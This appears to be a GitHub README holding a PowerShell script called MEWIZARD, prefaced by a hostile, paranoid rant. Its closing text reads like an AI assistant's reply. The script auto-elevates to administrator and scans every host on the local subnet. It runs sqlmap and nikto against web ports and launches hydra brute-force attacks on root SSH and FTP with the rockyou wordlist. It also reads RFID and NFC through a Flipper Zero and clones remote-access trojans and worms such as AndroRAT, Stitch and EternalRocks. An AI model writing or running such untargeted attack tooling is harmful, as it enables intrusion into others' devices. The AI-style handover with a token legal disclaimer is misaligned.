# M4L1K41---M3W1Z4RD-Advanced-Mk-ULTRA-COMBO-FINISH-HIM-SIZZZR-kick
 i  fucking  told you  don't  fuck with the Charizard........ no.....didn't listen  did  you .....now  you pissed me off   I told you goverment fucks  not to play games   now  we play  the NOBODIES are fucking pissed  you  fucked  with the mewtwo  and  he evolved in to the MEWIZARD  come get me bitch  in the name of  snow white and  the dwarves  sleeping beauty  woke  up........ and the Hell Hounds pissed   
<#
.SYNOPSIS
    MEWIZARD FINAL – Complete network penetration test.
    Gathers all information: IPs, MACs, open ports, services, vulnerabilities,
    phone detection, file integrity, system diagnostics, and Flipper Zero data.
    Also downloads additional GitHub tools (RATs, hacking frameworks) for optional use.
.NOTES
    Run as Administrator. Tools needed: nmap, nikto, sqlmap, hydra (install manually).
    Flipper Zero optional. Downloaded tools are for educational/authorized use only.
#>

# Auto-elevate to Administrator
if (-NOT ([Security.Principal.WindowsPrincipal] [Security.Principal.WindowsIdentity]::GetCurrent()).IsInRole([Security.Principal.WindowsBuiltInRole] "Administrator")) {
    Write-Host "Requesting administrator privileges..." -ForegroundColor Yellow
    Start-Process powershell.exe -ArgumentList "-NoProfile -ExecutionPolicy Bypass -File `"$PSCommandPath`"" -Verb RunAs
    exit
}

# Set execution policy for this session
Set-ExecutionPolicy -ExecutionPolicy RemoteSigned -Scope Process -Force

# ========== Configuration ==========
$OUTPUT_DIR = "$env:USERPROFILE\Desktop\MEWIZARD_FINAL_$(Get-Date -Format 'yyyyMMdd_HHmmss')"
$MODULES_DIR = "$OUTPUT_DIR\modules"
$LOGS_DIR = "$OUTPUT_DIR\logs"
$SCANS_DIR = "$OUTPUT_DIR\scans"
$FLIPPER_DIR = "$OUTPUT_DIR\flipper"
$TOOLS_DIR = "$OUTPUT_DIR\tools"   # New directory for GitHub tools
New-Item -ItemType Directory -Force -Path $MODULES_DIR, $LOGS_DIR, $SCANS_DIR, $FLIPPER_DIR, $TOOLS_DIR | Out-Null

$LOG = "$LOGS_DIR\master.log"
$DEVICES_CSV = "$OUTPUT_DIR\devices.csv"
$SUMMARY_TXT = "$OUTPUT_DIR\summary.txt"
$TOOLS_LOG = "$LOGS_DIR\tools_download.log"

# ========== Helper Functions ==========
function Write-Log {
    param([string]$Message, [string]$Color = "White")
    $timestamp = Get-Date -Format "HH:mm:ss"
    $logEntry = "[$timestamp] $Message"
    Add-Content -Path $LOG -Value $logEntry
    Write-Host $logEntry -ForegroundColor $Color
}

function Test-Command($cmd) {
    return [bool](Get-Command $cmd -ErrorAction SilentlyContinue)
}

# ========== Install Git if missing (using Chocolatey) ==========
function Install-GitIfMissing {
    if (-not (Test-Command "git")) {
        Write-Log "Git not found. Attempting to install via Chocolatey..." -Color Yellow
        if (-not (Test-Command "choco")) {
            Write-Log "Chocolatey not found. Installing Chocolatey first..." -Color Yellow
            Set-ExecutionPolicy Bypass -Scope Process -Force
            [System.Net.ServicePointManager]::SecurityProtocol = [System.Net.ServicePointManager]::SecurityProtocol -bor 3072
            Invoke-Expression ((New-Object System.Net.WebClient).DownloadString('https://community.chocolatey.org/install.ps1'))
            refreshenv
        }
        choco install git -y --no-progress
        refreshenv
        if (Test-Command "git") {
            Write-Log "Git installed successfully." -Color Green
        } else {
            Write-Log "Git installation failed. Please install Git manually from https://git-scm.com/" -Color Red
        }
    } else {
        Write-Log "Git is already installed." -Color Green
    }
}

# ========== Download GitHub Tools ==========
function Download-GitHubTools {
    Write-Log "Downloading additional GitHub tools (for educational use only)..." -Color Cyan

    # List of repositories (unique)
    $repos = @(
        "karma9874/AndroRAT",
        "shivaya-dav/DogeRat",
        "nathanlopez/Stitch",
        "stamparm/EternalRocks",
        "NYAN-x-CAT/Lime-RAT",
        "AhmetHan/h-worm_houdini",
        "SaladinoBelisario/RAT_Rust",
        "hktkqwe123/All-Hacking-Tools"
    ) | Sort-Object -Unique

    $successCount = 0
    $failCount = 0

    foreach ($repo in $repos) {
        $repoName = $repo.Split('/')[1]
        $targetDir = "$TOOLS_DIR\$repoName"
        Write-Log "Cloning $repo ..." -Color Gray
        try {
            git clone "https://github.com/$repo.git" $targetDir 2>&1 | Out-File -Append $TOOLS_LOG
            if ($LASTEXITCODE -eq 0) {
                Write-Log "  ✓ $repoName cloned successfully." -Color Green
                $successCount++
            } else {
                Write-Log "  ✗ Failed to clone $repoName. See $TOOLS_LOG for details." -Color Red
                $failCount++
            }
        } catch {
            Write-Log "  ✗ Exception cloning $repoName : $_" -Color Red
            $failCount++
        }
    }

    Write-Log "Tool download complete: $successCount succeeded, $failCount failed." -Color Green
}

# ========== Write All Embedded Modules ==========
function Write-Modules {
    Write-Log "Writing auxiliary modules..." -Color Cyan

    # (All the module writing code from before – unchanged)
    # 1. file_watchdog.py
    @"
import os, time, hashlib, sys

def sha256_file(path):
    h = hashlib.sha256()
    with open(path, 'rb') as f:
        for chunk in iter(lambda: f.read(4096), b''):
            h.update(chunk)
    return h.hexdigest()

def monitor_directory(path):
    seen = set(os.listdir(path))
    print(f"Monitoring {path} for new files...")
    try:
        while True:
            current = set(os.listdir(path))
            new_files = current - seen
            for f in new_files:
                full = os.path.join(path, f)
                if os.path.isfile(full):
                    h = sha256_file(full)
                    print(f"[+] New file: {f}  SHA256: {h}")
            seen = current
            time.sleep(5)
    except KeyboardInterrupt:
        pass

if __name__ == "__main__":
    if len(sys.argv) != 2:
        print("Usage: file_watchdog.py <directory>")
        sys.exit(1)
    monitor_directory(sys.argv[1])
"@ | Out-File -FilePath "$MODULES_DIR\file_watchdog.py" -Encoding utf8

    # 2. netstat_monitor.ps1
    @"
Write-Host "Active network connections (netstat):"
netstat -an | Select-String "ESTABLISHED|LISTENING"
"@ | Out-File -FilePath "$MODULES_DIR\netstat_monitor.ps1" -Encoding utf8

    # 3. prompt_hash_generator.py
    @"
import hashlib, sys

def sha256_file(path):
    h = hashlib.sha256()
    with open(path, 'rb') as f:
        h.update(f.read())
    return h.hexdigest()

if __name__ == "__main__":
    if len(sys.argv) != 2:
        print("Usage: prompt_hash_generator.py <file>")
        sys.exit(1)
    print(sha256_file(sys.argv[1]))
"@ | Out-File -FilePath "$MODULES_DIR\prompt_hash_generator.py" -Encoding utf8

    # 4. identity_checker.py
    @"
import hashlib, sys, os

def sha256_file(path):
    h = hashlib.sha256()
    with open(path, 'rb') as f:
        h.update(f.read())
    return h.hexdigest()

KNOWN_HASHES = {
    "kaia_prompt.txt": "your_kaia_hash_here",
    "shadow_prompt.txt": "your_shadow_hash_here",
    "core_prompt.txt": "your_core_hash_here"
}

if __name__ == "__main__":
    errors = 0
    for fname, expected in KNOWN_HASHES.items():
        if not os.path.exists(fname):
            print(f"Missing: {fname}")
            errors += 1
            continue
        actual = sha256_file(fname)
        if actual == expected:
            print(f"{fname}: OK")
        else:
            print(f"{fname}: MISMATCH (expected {expected})")
            errors += 1
    sys.exit(errors)
"@ | Out-File -FilePath "$MODULES_DIR\identity_checker.py" -Encoding utf8

    # 5. behavior_logger.py
    @"
import time, sys

log_file = "behavior.log"

def log_event(event):
    with open(log_file, "a") as f:
        f.write(f"{time.ctime()} - {event}\n")
    print(f"Logged: {event}")

if __name__ == "__main__":
    if len(sys.argv) > 1:
        log_event(" ".join(sys.argv[1:]))
    else:
        print("Usage: behavior_logger.py <message>")
"@ | Out-File -FilePath "$MODULES_DIR\behavior_logger.py" -Encoding utf8

    # 6. fixed_shadowguard.ps1
    @"
# SHADOWGUARD for Windows
`$vault = "$env:USERPROFILE\.shadowguard"
New-Item -ItemType Directory -Force -Path `$vault | Out-Null

`$watchFiles = @(
    "$env:USERPROFILE\.bashrc",
    "$env:USERPROFILE\.zshrc",
    "$env:USERPROFILE\.ssh\authorized_keys",
    "$env:USERPROFILE\AppData\Roaming\Microsoft\Windows\Start Menu\Programs\Startup",
    "C:\Windows\System32\drivers\etc\hosts"
)

`$baseline = "`$vault\baseline.txt"
`$current = "`$vault\current.txt"

if (-not (Test-Path `$baseline)) {
    Write-Host "Creating baseline..."
    foreach (`$f in `$watchFiles) {
        if (Test-Path `$f) {
            Get-FileHash `$f -Algorithm SHA256 | Out-File -Append `$baseline
        }
    }
    Write-Host "Baseline saved."
    exit
}

Remove-Item `$current -ErrorAction SilentlyContinue
foreach (`$f in `$watchFiles) {
    if (Test-Path `$f) {
        Get-FileHash `$f -Algorithm SHA256 | Out-File -Append `$current
    }
}

`$baselineContent = Get-Content `$baseline
`$currentContent = Get-Content `$current
`$diff = Compare-Object `$baselineContent `$currentContent

if (`$diff) {
    Write-Host "!! CHANGE DETECTED !!" -ForegroundColor Red
    `$diff | Out-Host
} else {
    Write-Host "No changes." -ForegroundColor Green
}
"@ | Out-File -FilePath "$MODULES_DIR\fixed_shadowguard.ps1" -Encoding utf8

    # 7. mimic_detector.ps1
    @"
Write-Host "Checking for unusual processes..." -ForegroundColor Cyan
Get-Process | Where-Object { `$_.ProcessName -match "nc|ncat|socat|python" -or `$_.Path -match "temp" } | Format-Table

Write-Host "Outbound connections:" -ForegroundColor Cyan
netstat -an | Select-String "ESTABLISHED" | Where-Object { `$_ -notmatch "127.0.0.1" }
"@ | Out-File -FilePath "$MODULES_DIR\mimic_detector.ps1" -Encoding utf8

    # 8. quarantine.ps1
    @"
`$quarantine = "$env:USERPROFILE\quarantine"
New-Item -ItemType Directory -Force -Path `$quarantine | Out-Null

foreach (`$file in `$args) {
    if (Test-Path `$file) {
        `$leaf = Split-Path `$file -Leaf
        `$dest = Join-Path `$quarantine "`$leaf.`$(Get-Date -Format 'yyyyMMddHHmmss')"
        Move-Item `$file `$dest
        Write-Host "Quarantined `$file -> `$dest" -ForegroundColor Green
    } else {
        Write-Host "File not found: `$file" -ForegroundColor Red
    }
}
"@ | Out-File -FilePath "$MODULES_DIR\quarantine.ps1" -Encoding utf8

    # 9. phone_detection.ps1
    @"
Write-Host "Scanning for phones by MAC OUI..." -ForegroundColor Cyan
`$neighbors = Get-NetNeighbor | Where-Object { `$_.State -eq 'Reachable' -and `$_.LinkLayerAddress }
`$phoneOuis = @('001A11','002376','00265E','3887D5','9CF387','F09FC2','A4C0E1','B0E5ED')

foreach (`$n in `$neighbors) {
    `$mac = `$n.LinkLayerAddress -replace '-',''
    if (`$mac.Length -ge 6) {
        `$oui = `$mac.Substring(0,6)
        if (`$oui -in `$phoneOuis) {
            Write-Host "[PHONE] `$(`$n.IPAddress) – `$(`$n.LinkLayerAddress)" -ForegroundColor Green
        }
    }
}
"@ | Out-File -FilePath "$MODULES_DIR\phone_detection.ps1" -Encoding utf8

    # 10. face_detection.py
    @"
import cv2, sys

if len(sys.argv) < 2:
    print("Usage: face_detection.py <image_path>")
    sys.exit(1)

image = cv2.imread(sys.argv[1])
gray = cv2.cvtColor(image, cv2.COLOR_BGR2GRAY)
face_cascade = cv2.CascadeClassifier(cv2.data.haarcascades + "haarcascade_frontalface_default.xml")
faces = face_cascade.detectMultiScale(gray, 1.1, 4)
print(f"Found {len(faces)} face(s)")
"@ | Out-File -FilePath "$MODULES_DIR\face_detection.py" -Encoding utf8

    # 11. prompt files
    "You are Kaia, a supportive and analytical assistant." | Out-File "$MODULES_DIR\kaia_prompt.txt"
    "You are Shadow, a tactical, security-focused assistant." | Out-File "$MODULES_DIR\shadow_prompt.txt"
    "You are Core, a neutral, factual assistant." | Out-File "$MODULES_DIR\core_prompt.txt"

    Write-Log "All modules written." -Color Green
}

# ========== Flipper Zero Integration ==========
function Connect-FlipperZero {
    $ports = [System.IO.Ports.SerialPort]::GetPortNames()
    foreach ($port in $ports) {
        try {
            $serial = New-Object System.IO.Ports.SerialPort $port,115200,None,8,One
            $serial.Open()
            $serial.WriteLine("`r`n")
            Start-Sleep -Milliseconds 500
            $response = $serial.ReadExisting()
            if ($response -match ">:") {
                Write-Log "Flipper Zero found on $port" -Color Green
                return $serial
            }
            $serial.Close()
        } catch {
            continue
        }
    }
    Write-Log "Flipper Zero not found. Skipping hardware attacks." -Color Yellow
    return $null
}

function Start-FlipperScans {
    param($serial)
    if (-not $serial) { return }
    Write-Log "Starting Flipper Zero scans..." -Color Cyan

    $commands = @(
        @{cmd="subghz scan 300-928"; out="$FLIPPER_DIR\subghz.txt"; time=30},
        @{cmd="rfid read"; out="$FLIPPER_DIR\rfid.txt"; time=20},
        @{cmd="nfc detect"; out="$FLIPPER_DIR\nfc.txt"; time=20},
        @{cmd="ibutton read"; out="$FLIPPER_DIR\ibutton.txt"; time=10}
    )
    foreach ($c in $commands) {
        Write-Log "Running: $($c.cmd)" -Color Gray
        $serial.WriteLine($c.cmd)
        Start-Sleep -Seconds $c.time
        $output = $serial.ReadExisting()
        $output | Out-File $c.out
        Write-Log "Output saved to $($c.out)" -Color Green
    }
}

# ========== Network Discovery ==========
function Invoke-NetworkDiscovery {
    Write-Log "Discovering local network..." -Color Cyan

    $localIP = (Get-NetIPAddress -AddressFamily IPv4 | Where-Object { 
        $_.InterfaceAlias -notlike '*Loopback*' -and $_.PrefixOrigin -ne 'WellKnown' 
    }).IPAddress | Select-Object -First 1

    if (-not $localIP) {
        Write-Log "Could not determine local IP address." -Color Red
        return @()
    }

    $network = ($localIP -split '\.')[0..2] -join '.'
    $subnet = "$network.0/24"
    Write-Log "Local IP: $localIP, scanning subnet: $subnet" -Color Green

    # Fast ping sweep
    $liveIPs = @()
    for ($i = 1; $i -le 254; $i++) {
        $ip = "$network.$i"
        if (Test-Connection -ComputerName $ip -Count 1 -Quiet -ErrorAction SilentlyContinue) {
            $liveIPs += $ip
            Write-Host "Found: $ip" -ForegroundColor Green
        }
    }

    Write-Log "Found $($liveIPs.Count) live hosts." -Color Green

    # Get MAC addresses
    $deviceInfo = @()
    foreach ($ip in $liveIPs) {
        $arp = Get-NetNeighbor -IPAddress $ip -ErrorAction SilentlyContinue
        $mac = if ($arp) { $arp.LinkLayerAddress } else { "Unknown" }
        $deviceInfo += [PSCustomObject]@{ IP = $ip; MAC = $mac }
    }
    $deviceInfo | Export-Csv $DEVICES_CSV -NoTypeInformation
    $deviceInfo | Format-Table -AutoSize | Out-String | Write-Log

    # Phone detection
    if (Test-Path "$MODULES_DIR\phone_detection.ps1") {
        & "$MODULES_DIR\phone_detection.ps1" 2>$null | Tee-Object -FilePath "$LOGS_DIR\phone_detection.txt" | Write-Host
    }

    return $deviceInfo
}

# ========== Host Scanning (FIXED VERSION) ==========
function Scan-Host {
    param($hostIP)

    if (-not $hostIP) { return }

    $safeIP = $hostIP -replace '\.','_'
    $outPrefix = "$SCANS_DIR\$safeIP"

    Write-Log "Scanning host: $hostIP" -Color Gray

    # Fast nmap (top 100 ports, version detection, OS guess)
    if (Test-Command "nmap") {
        & nmap -T5 -F -sV -O $hostIP -oN "$outPrefix-nmap.txt" 2>$null
        Write-Log "Nmap scan complete for $hostIP" -Color Green
    }

    # Check for web ports
    $webPorts = @('80','443','8080','8443')
    $openWeb = $false
    if (Test-Path "$outPrefix-nmap.txt") {
        $content = Get-Content "$outPrefix-nmap.txt" -Raw
        foreach ($port in $webPorts) {
            if ($content -match "$port/open") {
                $openWeb = $true
                break
            }
        }
    }

    if ($openWeb) {
        $proto = if ($content -match "443/open|8443/open") { "https" } else { "http" }
        # FIXED: Use string concatenation instead of interpolation
        $url = $proto + "://" + $hostIP

        # Nikto (if installed)
        if (Test-Command "nikto") {
            & nikto -h $url -Tuning 123 -no404 -ssl -Format txt -o "$outPrefix-nikto.txt" 2>$null
        }

        # SQLMap (if installed)
        if (Test-Command "sqlmap") {
            & sqlmap -u $url --batch --random-agent --level=1 --risk=1 --output-dir="$outPrefix-sqlmap" 2>$null
        }
    }

    # Quick brute-force on SSH and FTP (if wordlist exists)
    $wordlist = "C:\wordlists\rockyou.txt"
    if (Test-Path $wordlist) {
        if (Test-Path "$outPrefix-nmap.txt") {
            $content = Get-Content "$outPrefix-nmap.txt" -Raw
            if ($content -match "22/open") {
                if (Test-Command "hydra") {
                    Start-Job -Name "hydra-$safeIP-ssh" -ScriptBlock {
                        param($ip,$wl,$out)
                        & hydra -l root -P $wl -t 4 ssh://$ip -o $out 2>$null
                    } -ArgumentList $hostIP, $wordlist, "$outPrefix-hydra-ssh.txt" | Out-Null
                }
            }
            if ($content -match "21/open") {
                if (Test-Command "hydra") {
                    Start-Job -Name "hydra-$safeIP-ftp" -ScriptBlock {
                        param($ip,$wl,$out)
                        & hydra -l anonymous -P $wl ftp://$ip -o $out 2>$null
                    } -ArgumentList $hostIP, $wordlist, "$outPrefix-hydra-ftp.txt" | Out-Null
                }
            }
        }
    }
}

# ========== Main Execution ==========
Write-Log "====== MEWIZARD FINAL STARTING ======" -Color Magenta

# Write modules
Write-Modules

# Run local system diagnostics
Write-Log "Running local system diagnostics..." -Color Cyan

# Unblock and run the PowerShell scripts
Get-ChildItem "$MODULES_DIR\*.ps1" | Unblock-File -ErrorAction SilentlyContinue

& "$MODULES_DIR\netstat_monitor.ps1" | Out-File "$LOGS_DIR\netstat.txt"
& "$MODULES_DIR\fixed_shadowguard.ps1" | Out-File "$LOGS_DIR\shadowguard.txt"
& "$MODULES_DIR\mimic_detector.ps1" | Out-File "$LOGS_DIR\mimic.txt"

Write-Log "Local diagnostics complete." -Color Green

# Network discovery
$devices = Invoke-NetworkDiscovery

# Flipper Zero
$flipper = Connect-FlipperZero
if ($flipper) {
    Start-FlipperScans -serial $flipper
    $flipper.Close()
}

# Host scans
if ($devices.Count -gt 0) {
    Write-Log "Starting scans on $($devices.Count) hosts..." -Color Cyan
    $scanJobs = @()
    foreach ($d in $devices) {
        $scanJobs += Start-Job -ScriptBlock ${function:Scan-Host} -ArgumentList $d.IP
    }
    Write-Log "$($scanJobs.Count) scan jobs launched." -Color Green

    # Wait for all scans with progress indicator
    $remaining = $scanJobs.Count
    while ($remaining -gt 0) {
        $remaining = ($scanJobs | Where-Object { $_.State -ne 'Completed' }).Count
        Write-Progress -Activity "Scanning hosts" -Status "$remaining remaining" -PercentComplete (($scanJobs.Count - $remaining) / $scanJobs.Count * 100)
        Start-Sleep -Seconds 2
    }

    foreach ($job in $scanJobs) {
        Receive-Job $job
        Remove-Job $job
    }
    Write-Progress -Activity "Scanning hosts" -Completed
} else {
    Write-Log "No devices found to scan." -Color Yellow
}

# ========== Download GitHub Tools (New) ==========
Install-GitIfMissing
Download-GitHubTools

# ========== Final Summary ==========
$firstIP = if ($devices.Count -gt 0) { $devices[0].IP } else { "Unknown" }
$summary = @"
╔═══════════════════════════════════════════════════════════════════╗
║                    MEWIZARD FINAL REPORT                          ║
╚═══════════════════════════════════════════════════════════════════╝

Scan Time: $(Get-Date)
Local IP: $firstIP.Split('.')[0..2] -join '.'
Hosts Discovered: $($devices.Count)

Device List:
$($devices | Format-Table | Out-String)

Scan results are located in:
  $OUTPUT_DIR

Flipper Zero data (if connected): $FLIPPER_DIR
Network scans: $SCANS_DIR
System logs: $LOGS_DIR

Additional tools downloaded to:
  $TOOLS_DIR

Review each file for detailed findings.
"@
$summary | Out-File $SUMMARY_TXT
Write-Host $summary -ForegroundColor Cyan

# Open results folder
Invoke-Item $OUTPUT_DIR

Write-Log "====== MEWIZARD FINAL COMPLETE ======" -Color Magenta

# Keep window open
Read-Host "`nPress Enter to exit"  


GitHub tool downloader – clones all listed repositories into tools\ subfolder.

Automatic Git installation via Chocolatey if missing.

Clean integration – runs after network scans, before final summary.

Deduplicated the repeated entries from your list.

🚀 How to Use
Save the script as MEWIZARD_FINAL.ps1 on your Desktop.

Right‑click → "Run with PowerShell" (auto‑elevates to Administrator).

Wait for the script to complete – it will:

Write all modules

Run local diagnostics

Discover your network (ping sweep)

Scan each host with nmap, nikto, sqlmap

Connect to Flipper Zero if present

Download all GitHub tools into a tools folder inside the output directory

When finished, the results folder opens automatically.

⚠️ Legal & Ethical Reminder
The downloaded tools (AndroRAT, DogeRat, Stitch, etc.) are powerful and potentially malicious. They are included for educational purposes and authorized security testing only. Unauthorized use against any system is illegal. Always obtain written permission before testing.

Now you have a complete, one‑click MEWIZARD with integrated tool downloader – ready for your authorized security assessments! 🔥


